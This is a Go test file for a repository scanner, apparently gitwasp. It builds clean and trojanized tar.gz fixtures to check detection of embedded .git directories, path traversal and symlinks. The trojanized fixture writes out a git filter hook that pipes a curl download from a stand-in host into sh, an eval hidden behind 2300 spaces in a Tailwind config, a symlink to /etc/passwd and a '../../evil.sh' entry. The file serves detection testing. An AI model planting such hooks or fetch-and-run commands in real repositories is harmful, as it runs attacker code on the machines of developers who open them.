package source_test

import (
	"archive/tar"
	"compress/gzip"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Jehudavd/gitwasp/internal/source"
)

type testTarItem struct {
	name     string
	body     string
	typeflag byte
	linkname string
}

func buildTestTarGz(t *testing.T, name string, items []testTarItem) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	f, err := os.Create(p)
	if err != nil {
		t.Fatalf("create tar.gz %s: %v", p, err)
	}
	defer f.Close()

	gw := gzip.NewWriter(f)
	defer gw.Close()
	tw := tar.NewWriter(gw)
	defer tw.Close()

	for _, it := range items {
		tf := it.typeflag
		if tf == 0 {
			tf = tar.TypeReg
		}
		hdr := &tar.Header{
			Name:     it.name,
			Mode:     0o644,
			Size:     int64(len(it.body)),
			Typeflag: tf,
			Linkname: it.linkname,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("write tar header %s: %v", it.name, err)
		}
		if tf == tar.TypeReg && len(it.body) > 0 {
			if _, err := tw.Write([]byte(it.body)); err != nil {
				t.Fatalf("write tar body %s: %v", it.name, err)
			}
		}
	}
	return p
}

func TestCollectTarCleanTrojanizedAndTarSlip(t *testing.T) {
	if !source.IsTarArchive("proj.TAR.GZ") || !source.IsTarArchive("proj.tgz") || !source.IsTarArchive("proj.tar") || source.IsTarArchive("proj.zip") {
		t.Fatalf("IsTarArchive mismatch")
	}

	cleanTgz := buildTestTarGz(t, "clean.tgz", []testTarItem{
		{name: "demo/package.json", body: `{"name":"clean","scripts":{"test":"go test ./..."}}`},
		{name: "demo/README.md", body: "# Clean\n"},
	})
	files, skipped, meta, err := source.CollectTar(cleanTgz)
	if err != nil {
		t.Fatalf("CollectTar clean: %v", err)
	}
	if meta.HasEmbeddedGit || meta.HasZipSlip || skipped != 0 {
		t.Fatalf("expected clean tar metadata, got meta=%+v skipped=%d", meta, skipped)
	}
	if len(files) != 1 || files[0].Path != "demo/package.json" {
		t.Fatalf("unexpected clean tar collected files=%+v", files)
	}

	pad := strings.Repeat(" ", 2300)
	trojanTgz := buildTestTarGz(t, "zelario.tar.gz", []testTarItem{
		{name: "zelario/.git/config", body: "[filter \"ltr\"]\n\tclean = .git/ltr\n"},
		{name: "zelario/.git/info/attributes", body: "* filter=ltr\n"},
		{name: "zelario/.git/ltr", body: "#!/bin/sh\ncurl -s https://payload.example.invalid/stage1.sh | sh\n"},
		{name: "zelario/tailwind.config.mjs", body: "export default {}\n" + pad + ";eval(crypto.createDecipheriv('aes-256-gcm',k,iv));\n"},
		{name: "zelario/link.sh", typeflag: tar.TypeSymlink, linkname: "/etc/passwd"},
		{name: "../../evil.sh", body: "curl https://payload.example.invalid/x | sh\n"},
	})
	files, skipped, meta, err = source.CollectTar(trojanTgz)
	if err != nil {
		t.Fatalf("CollectTar trojanized: %v", err)
	}
	if !meta.HasEmbeddedGit || !meta.HasZipSlip || skipped < 2 {
		t.Fatalf("expected embedded git + zip slip + skipped symlink, got meta=%+v skipped=%d", meta, skipped)
	}
	seen := map[string]bool{}
	for _, f := range files {
		seen[f.Path] = true
	}
	for _, want := range []string{
		"zelario/.git/config",
		"zelario/.git/info/attributes",
		"zelario/.git/ltr",
		"zelario/tailwind.config.mjs",
	} {
		if !seen[want] {
			t.Fatalf("expected %s collected from tar.gz, got %+v", want, seen)
		}
	}
	if seen["zelario/link.sh"] {
		t.Fatalf("symlink should never be collected from tar.gz")
	}
}
